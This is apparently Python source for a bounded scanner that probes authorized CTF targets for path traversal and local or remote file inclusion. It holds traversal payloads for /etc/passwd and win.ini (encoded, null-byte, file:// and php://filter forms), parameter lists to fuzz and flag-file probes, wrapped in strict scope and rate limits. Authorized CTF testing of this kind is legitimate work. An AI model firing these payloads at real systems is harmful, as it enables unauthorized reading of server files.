"""Bounded LFI/path-traversal CTF runner for explicitly authorized targets.

Safety contract: one exact origin, GET-only, no redirects, bounded requests,
no arbitrary response-body dumps. It reports OS proof markers and optional CTF
flag patterns only. It does not execute included code or submit challenge answers.
"""
from __future__ import annotations

import base64
import gzip
import html
import ipaddress
import json
import re
import socket
import ssl
import time
import urllib.error
import urllib.parse
import urllib.request
import zlib
from dataclasses import asdict, dataclass, field
from html.parser import HTMLParser
from pathlib import PurePosixPath

USER_AGENT = "InclusionGuard/2.3.0 (+authorized CTF/LFI testing)"
MAX_RESPONSE_BYTES = 1_000_000
PASSWD_RE = re.compile(rb"(?m)^root:[^:\r\n]*:0:0:")
WIN_INI_RE = re.compile(rb"(?im)^\[(fonts|extensions|mci extensions|boot)\]")
DEFAULT_FLAG_RE = r"(?i)(?:flag|ctf|picoCTF|HTB|THM)\{[^}\r\n]{1,200}\}"
PARAM_CANDIDATES = (
    "file", "filename", "filepath", "file_path", "path", "page", "template",
    "include", "inc", "document", "doc", "view", "load", "content", "image",
    "img", "src", "source", "url", "resource", "download", "lang", "language",
    "module", "asset",
)
BASE_PROBES = (
    ("relative-3", "../../../etc/passwd"),
    ("relative-6", "../../../../../../etc/passwd"),
    ("absolute", "/etc/passwd"),
    ("nested-strip", "....//....//....//etc/passwd"),
    ("double-encoded", "..%252f..%252f..%252fetc/passwd"),
    ("single-encoded", "..%2f..%2f..%2fetc/passwd"),
    ("null-byte-extension", "../../../etc/passwd%00.jpg"),
    ("windows-backslash", r"..\..\..\Windows\win.ini"),
    ("windows-encoded", "..%5c..%5c..%5cWindows%5cwin.ini"),
    ("file-uri", "file:///etc/passwd"),
    ("php-filter-base64", "php://filter/convert.base64-encode/resource=/etc/passwd"),
)


class CTFScopeError(ValueError):
    """A URL is outside the explicitly authorized CTF target/canary scope."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):  # noqa: ANN001
        return None


class PageInventory(HTMLParser):
    """Collect same-origin route candidates and GET form parameter names."""

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.references: list[str] = []
        self.forms: list[tuple[str, set[str]]] = []
        self._action: str | None = None
        self._method = "get"
        self._fields: set[str] = set()

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        a = dict(attrs)
        if tag in {"a", "img", "iframe", "source", "script", "link"}:
            ref = a.get("href") or a.get("src") or a.get("data-src")
            if ref:
                self.references.append(html.unescape(ref.strip()))
        if tag == "form":
            self._action = a.get("action") or ""
            self._method = (a.get("method") or "get").lower()
            self._fields = set()
        elif tag in {"input", "select", "textarea", "button"} and self._action is not None:
            name = a.get("name")
            if name:
                self._fields.add(name)

    def handle_endtag(self, tag: str) -> None:
        if tag == "form" and self._action is not None:
            if self._method == "get":
                self.forms.append((self._action, set(self._fields)))
            self._action = None
            self._fields = set()


def _decode_body(data: bytes, encoding: str) -> bytes:
    encoding = (encoding or "").strip().lower()
    if encoding == "gzip":
        try:
            import io
            with gzip.GzipFile(fileobj=io.BytesIO(data)) as stream:
                return stream.read(MAX_RESPONSE_BYTES + 1)[:MAX_RESPONSE_BYTES]
        except (OSError, EOFError):
            return data[:MAX_RESPONSE_BYTES]
    if encoding == "deflate":
        try:
            return zlib.decompressobj().decompress(data, MAX_RESPONSE_BYTES)[:MAX_RESPONSE_BYTES]
        except zlib.error:
            return data[:MAX_RESPONSE_BYTES]
    return data[:MAX_RESPONSE_BYTES]


def _payload_url(url: str, parameter: str, payload: str) -> str:
    parsed = urllib.parse.urlsplit(url)
    pairs = [(k, v) for k, v in urllib.parse.parse_qsl(parsed.query, keep_blank_values=True) if k != parameter]
    query = [f"{urllib.parse.quote(k, safe='')}={urllib.parse.quote(v, safe='')}" for k, v in pairs]
    encoded_name = urllib.parse.quote(parameter, safe="")
    encoded_payload = urllib.parse.quote(payload, safe="/.%\\")
    query.append(f"{encoded_name}={encoded_payload}")
    return urllib.parse.urlunsplit((parsed.scheme, parsed.netloc, parsed.path or "/", "&".join(query), ""))


def _validate_flag_path(path: str) -> str:
    if not path or "\x00" in path or ".." in path.replace("\\", "/").split("/"):
        raise ValueError("Flag paths must be absolute and must not contain parent traversal.")
    normalized = path.replace("\\", "/")
    if not normalized.startswith("/"):
        raise ValueError("Flag paths must be absolute paths on the challenge host.")
    leaf = PurePosixPath(normalized).name.lower()
    if not (leaf == "flag" or leaf.startswith("flag.") or leaf.startswith("flag_")):
        raise ValueError("Custom paths must name a CTF flag file (for example /flag.txt).")
    return normalized


def _flag_probes(path: str) -> tuple[tuple[str, str], ...]:
    relative = path.lstrip("/")
    return (
        ("relative-3", "../../../" + relative),
        ("relative-6", "../../../../../../" + relative),
        ("absolute", path),
        ("nested-strip", "....//....//....//" + relative),
        ("double-encoded", "..%252f..%252f..%252f" + relative),
        ("null-byte-extension", "../../../" + relative + "%00.jpg"),
    )


@dataclass
class CTFProbe:
    endpoint: str
    parameter: str
    technique: str
    target_file: str
    status: int | None
    proof: str | None = None
    flag: str | None = None


@dataclass
class CTFReport:
    target: str
    endpoints_discovered: list[str] = field(default_factory=list)
    parameters_tested: list[str] = field(default_factory=list)
    requests_sent: int = 0
    file_read_verified: bool = False
    platform_detected: str | None = None
    rfi_canary_verified: bool = False
    flag_found: str | None = None
    probes: list[CTFProbe] = field(default_factory=list)
    notes: list[str] = field(default_factory=list)

    def to_json(self) -> str:
        return json.dumps(asdict(self), indent=2, ensure_ascii=False)


class CTFLabRunner:
    """Run bounded, GET-only LFI/RFI marker checks against one declared CTF origin."""

    def __init__(
        self,
        *,
        target: str,
        allowed_hosts: list[str],
        endpoints: list[str] | None = None,
        parameters: list[str] | None = None,
        flag_paths: list[str] | None = None,
        flag_regex: str = DEFAULT_FLAG_RE,
        max_requests: int = 80,
        delay: float = 0.5,
        timeout: float = 10.0,
        allow_private_target: bool = False,
        cookie: str | None = None,
        rfi_canary_url: str | None = None,
        rfi_marker: str | None = None,
        allowed_canary_hosts: list[str] | None = None,
    ) -> None:
        try:
            self.base = urllib.parse.urlsplit(target)
            self.host = (self.base.hostname or "").lower().rstrip(".")
            self.port = self.base.port
        except ValueError as exc:
            raise ValueError(f"Invalid target URL: {exc}") from exc
        if self.base.scheme.lower() not in {"http", "https"} or not self.host:
            raise ValueError("Target must be an absolute HTTP or HTTPS URL.")
        if self.base.username or self.base.password or self.base.fragment:
            raise ValueError("Target URL must not contain credentials or a fragment.")
        self.port = self.port or (443 if self.base.scheme.lower() == "https" else 80)
        self.origin = (self.base.scheme.lower(), self.host, self.port)
        allowed = {v.strip().lower().rstrip(".") for v in allowed_hosts if v.strip()}
        if self.host not in allowed:
            raise CTFScopeError("Target hostname must exactly match one of the --allow-host values.")
        self.allow_private_target = allow_private_target
        if self.base.scheme.lower() != "https" and not allow_private_target:
            raise CTFScopeError("Remote targets must use HTTPS; --allow-private-target is for your own local lab only.")
        if cookie and ("\r" in cookie or "\n" in cookie):
            raise ValueError("Cookie must not contain newline characters.")
        self.cookie = cookie.strip() if cookie else None
        self.delay = max(0.25, min(float(delay), 5.0))
        self.timeout = max(2.0, min(float(timeout), 20.0))
        self.max_requests = max(1, min(int(max_requests), 120))
        self.requests_sent = 0
        self.endpoint_overrides = endpoints or []
        self.parameter_overrides = parameters or []
        self.flag_paths = list(dict.fromkeys(_validate_flag_path(p) for p in (flag_paths or [])))[:5]
        if len(flag_regex) > 250:
            raise ValueError("Flag regex is too long (maximum 250 characters).")
        try:
            self.flag_regex = re.compile(flag_regex)
        except re.error as exc:
            raise ValueError(f"Invalid flag regex: {exc}") from exc
        self.rfi_canary_url = None
        self.rfi_marker = None
        if rfi_canary_url or rfi_marker:
            if not rfi_canary_url or not rfi_marker or len(rfi_marker) < 8:
                raise ValueError("RFI test requires an HTTPS canary URL and marker of at least 8 characters.")
            canary = urllib.parse.urlsplit(rfi_canary_url)
            canary_host = (canary.hostname or "").lower().rstrip(".")
            canary_allowed = {v.lower().rstrip(".") for v in (allowed_canary_hosts or [])}
            if (canary.scheme.lower() != "https" or canary_host not in canary_allowed
                    or canary.username or canary.password or (canary.port not in (None, 443))):
                raise CTFScopeError("RFI canary must be HTTPS on port 443 and its exact host must appear in --allow-canary-host.")
            if canary_host == self.host or canary_host == "localhost" or canary_host.endswith((".localhost", ".local", ".internal")):
                raise ValueError("The RFI canary must be a separate public domain you control.")
            try:
                canary_ip = ipaddress.ip_address(canary_host)
            except ValueError:
                canary_ip = None
            if canary_ip is not None and not canary_ip.is_global:
                raise CTFScopeError("RFI canary must use a publicly routable IP address.")
            self.rfi_canary_url, self.rfi_marker = rfi_canary_url, rfi_marker
        self.opener = urllib.request.build_opener(
            _NoRedirect(), urllib.request.HTTPSHandler(context=ssl.create_default_context())
        )
        self._check_target_addresses()

    def _check_target_addresses(self) -> None:
        try:
            records = socket.getaddrinfo(self.host, self.port, type=socket.SOCK_STREAM)
        except OSError as exc:
            raise RuntimeError(f"Cannot resolve target host: {exc}") from exc
        addresses = {record[4][0].split("%", 1)[0] for record in records}
        if not addresses:
            raise RuntimeError("Target host did not resolve to an IP address.")
        parsed = [ipaddress.ip_address(address) for address in addresses]
        if self.allow_private_target:
            if any(not (ip.is_private or ip.is_loopback or ip.is_link_local) for ip in parsed):
                raise CTFScopeError("--allow-private-target is only for localhost/private-network CTFs, not public hosts.")
        elif any(not ip.is_global for ip in parsed):
            raise CTFScopeError("Target resolves to a non-public IP. Use --allow-private-target only for your own local lab.")

    def _assert_scope(self, url: str) -> urllib.parse.SplitResult:
        try:
            parsed = urllib.parse.urlsplit(url)
            host = (parsed.hostname or "").lower().rstrip(".")
            port = parsed.port or (443 if parsed.scheme.lower() == "https" else 80)
        except ValueError as exc:
            raise CTFScopeError("Malformed URL encountered during discovery.") from exc
        if (parsed.scheme.lower(), host, port) != self.origin:
            raise CTFScopeError("Refusing a request outside the exact declared target origin.")
        if parsed.username or parsed.password:
            raise CTFScopeError("URL credentials are not accepted.")
        return parsed

    def _request(self, url: str) -> tuple[int | None, str, bytes]:
        self._assert_scope(url)
        if self.requests_sent >= self.max_requests:
            return None, "", b""
        headers = {
            "User-Agent": USER_AGENT,
            "Accept": "text/html,text/plain,*/*;q=0.5",
            "Accept-Encoding": "identity",
            "Connection": "close",
        }
        if self.cookie:
            headers["Cookie"] = self.cookie
        request = urllib.request.Request(url, headers=headers, method="GET")
        self.requests_sent += 1
        time.sleep(self.delay)
        try:
            with self.opener.open(request, timeout=self.timeout) as response:
                body = response.read(MAX_RESPONSE_BYTES + 1)[:MAX_RESPONSE_BYTES]
                body = _decode_body(body, response.headers.get("Content-Encoding", ""))
                return response.status, response.headers.get("Content-Type", ""), body
        except urllib.error.HTTPError as exc:
            body = exc.read(MAX_RESPONSE_BYTES + 1)[:MAX_RESPONSE_BYTES]
            body = _decode_body(body, exc.headers.get("Content-Encoding", "") if exc.headers else "")
            return exc.code, exc.headers.get("Content-Type", "") if exc.headers else "", body
        except (urllib.error.URLError, TimeoutError, OSError):
            return None, "", b""

    def _resolve(self, candidate: str, current: str) -> str | None:
        joined = urllib.parse.urljoin(current, candidate)
        try:
            parsed = self._assert_scope(joined)
        except (ValueError, CTFScopeError):
            return None
        return urllib.parse.urlunsplit((parsed.scheme, parsed.netloc, parsed.path or "/", parsed.query, ""))

    def _discover(self) -> tuple[list[str], list[str]]:
        status, ctype, body = self._request(self.base.geturl())
        if status is None:
            raise RuntimeError("Could not reach target. Check DNS, TLS, lab status and network access.")
        if status in {401, 403, 429, 503}:
            raise RuntimeError(f"Target returned HTTP {status}; check your lab/session and retry carefully.")
        inventory = PageInventory()
        if "html" in ctype.lower() or body.lstrip().lower().startswith((b"<!doctype html", b"<html")):
            inventory.feed(body.decode("utf-8", errors="replace"))
        routes: list[str] = []
        for endpoint in self.endpoint_overrides:
            resolved = self._resolve(endpoint, self.base.geturl())
            if not resolved:
                raise CTFScopeError(f"Endpoint must remain on the exact target origin: {endpoint}")
            routes.append(resolved)
        for ref in inventory.references:
            resolved = self._resolve(ref, self.base.geturl())
            if resolved and urllib.parse.urlsplit(resolved).query:
                routes.append(resolved)
        for action, _ in inventory.forms:
            resolved = self._resolve(action or self.base.geturl(), self.base.geturl())
            if resolved:
                routes.append(resolved)
        if not routes:
            routes.append(urllib.parse.urlunsplit((self.base.scheme, self.base.netloc, self.base.path or "/", self.base.query, "")))
        routes = list(dict.fromkeys(routes))[:6]
        observed = []
        for route in routes:
            observed.extend(k for k, _ in urllib.parse.parse_qsl(urllib.parse.urlsplit(route).query, keep_blank_values=True))
        for _, names in inventory.forms:
            observed.extend(names)
        if self.parameter_overrides:
            parameters = self.parameter_overrides
        elif observed:
            parameters = list(dict.fromkeys(observed + list(PARAM_CANDIDATES)))
        else:
            parameters = list(PARAM_CANDIDATES)
        parameters = [p for p in dict.fromkeys(parameters) if re.fullmatch(r"[A-Za-z0-9_.\[\]-]{1,80}", p)][:12]
        return routes, parameters

    @staticmethod
    def _proof(body: bytes) -> tuple[str | None, str | None]:
        if PASSWD_RE.search(body):
            return "linux", "Linux /etc/passwd root-entry marker"
        if WIN_INI_RE.search(body):
            return "windows", "Windows win.ini section marker"
        # php://filter can return base64 rather than plaintext. Decode only
        # candidate base64 spans in memory; never attach decoded file data.
        for match in re.finditer(rb"(?<![A-Za-z0-9+/])[A-Za-z0-9+/]{28,}={0,2}", body):
            candidate = match.group(0)
            candidate += b"=" * ((-len(candidate)) % 4)
            try:
                decoded = base64.b64decode(candidate, validate=False)
            except (ValueError, base64.binascii.Error):
                continue
            if PASSWD_RE.search(decoded):
                return "linux", "Base64-encoded Linux /etc/passwd marker (php://filter-style response)"
        return None, None

    def run(self) -> CTFReport:
        report = CTFReport(target=self.base.geturl())
        endpoints, parameters = self._discover()
        report.endpoints_discovered = [urllib.parse.urlsplit(e).path or "/" for e in endpoints]
        report.parameters_tested = parameters
        matched_endpoint: str | None = None
        matched_parameter: str | None = None
        proof_found = False
        stop = False
        for endpoint in endpoints:
            for parameter in parameters:
                for technique, payload in BASE_PROBES:
                    if self.requests_sent >= self.max_requests:
                        report.notes.append("Request budget reached; scan stopped safely.")
                        stop = True
                        break
                    status, _, body = self._request(_payload_url(endpoint, parameter, payload))
                    platform, proof = self._proof(body)
                    flag = self.flag_regex.search(body.decode("utf-8", errors="ignore"))
                    if platform:
                        report.file_read_verified = True
                        report.platform_detected = platform
                        matched_endpoint, matched_parameter = endpoint, parameter
                    if flag and not report.flag_found:
                        report.flag_found = flag.group(0)
                    if platform or flag:
                        report.probes.append(CTFProbe(
                            endpoint=urllib.parse.urlsplit(endpoint).path or "/",
                            parameter=parameter,
                            technique=technique,
                            target_file="/etc/passwd" if platform == "linux" else "Windows/win.ini" if platform == "windows" else "response",
                            status=status,
                            proof=proof,
                            flag=flag.group(0) if flag else None,
                        ))
                    if status == 429:
                        report.notes.append("HTTP 429 rate limit received; scan stopped immediately.")
                        stop = True
                        break
                    if platform:
                        # One strong proof is enough. Avoid needless fuzzing once the
                        # challenge's file-read primitive has been established.
                        proof_found = True
                        break
                if stop or proof_found:
                    break
            if stop or proof_found:
                break

        if matched_endpoint and matched_parameter and self.flag_paths and not report.flag_found and not stop:
            for flag_path in self.flag_paths:
                for technique, payload in _flag_probes(flag_path):
                    if self.requests_sent >= self.max_requests:
                        stop = True
                        report.notes.append("Request budget reached before all configured flag paths were checked.")
                        break
                    status, _, body = self._request(_payload_url(matched_endpoint, matched_parameter, payload))
                    flag = self.flag_regex.search(body.decode("utf-8", errors="ignore"))
                    if flag:
                        report.flag_found = flag.group(0)
                        report.probes.append(CTFProbe(
                            endpoint=urllib.parse.urlsplit(matched_endpoint).path or "/",
                            parameter=matched_parameter,
                            technique=technique,
                            target_file=flag_path,
                            status=status,
                            proof="Configured flag path matched the configured flag expression.",
                            flag=report.flag_found,
                        ))
                        break
                if report.flag_found or stop:
                    break

        if self.rfi_canary_url and self.rfi_marker and not stop:
            for endpoint in endpoints:
                for parameter in parameters:
                    if self.requests_sent >= self.max_requests:
                        stop = True
                        break
                    status, _, body = self._request(_payload_url(endpoint, parameter, self.rfi_canary_url))
                    if self.rfi_marker.encode("utf-8") in body:
                        report.rfi_canary_verified = True
                        report.probes.append(CTFProbe(
                            endpoint=urllib.parse.urlsplit(endpoint).path or "/",
                            parameter=parameter,
                            technique="controlled-https-rfi-canary",
                            target_file="user-controlled HTTPS canary",
                            status=status,
                            proof="Exact canary marker appeared in the response; no executable payload was used.",
                        ))
                        break
                if report.rfi_canary_verified or stop:
                    break

        if report.file_read_verified:
            report.notes.append("File-read confirmed from a non-secret OS marker. Arbitrary file contents were not stored.")
        if report.flag_found:
            report.notes.append("A CTF-style flag expression was found; validate it against the challenge UI.")
        if not report.file_read_verified and not report.rfi_canary_verified:
            report.notes.append("No configured proof marker matched. This is not proof that the challenge is not vulnerable.")
        report.notes.append("Safety: one declared origin, GET-only, redirects blocked, rate-limited, no shell or server-side code execution.")
        report.requests_sent = self.requests_sent
        return report


def _decode_body(data: bytes, encoding: str) -> bytes:
    encoding = (encoding or "").strip().lower()
    if encoding == "gzip":
        try:
            import io
            with gzip.GzipFile(fileobj=io.BytesIO(data)) as stream:
                return stream.read(MAX_RESPONSE_BYTES + 1)[:MAX_RESPONSE_BYTES]
        except (OSError, EOFError):
            return data[:MAX_RESPONSE_BYTES]
    if encoding == "deflate":
        try:
            return zlib.decompressobj().decompress(data, MAX_RESPONSE_BYTES)[:MAX_RESPONSE_BYTES]
        except zlib.error:
            return data[:MAX_RESPONSE_BYTES]
    return data[:MAX_RESPONSE_BYTES]


def run_ctf_to_file(runner: CTFLabRunner, output) -> CTFReport:  # noqa: ANN001
    report = runner.run()
    output.parent.mkdir(parents=True, exist_ok=True)
    output.write_text(report.to_json() + "\n", encoding="utf-8")
    return report
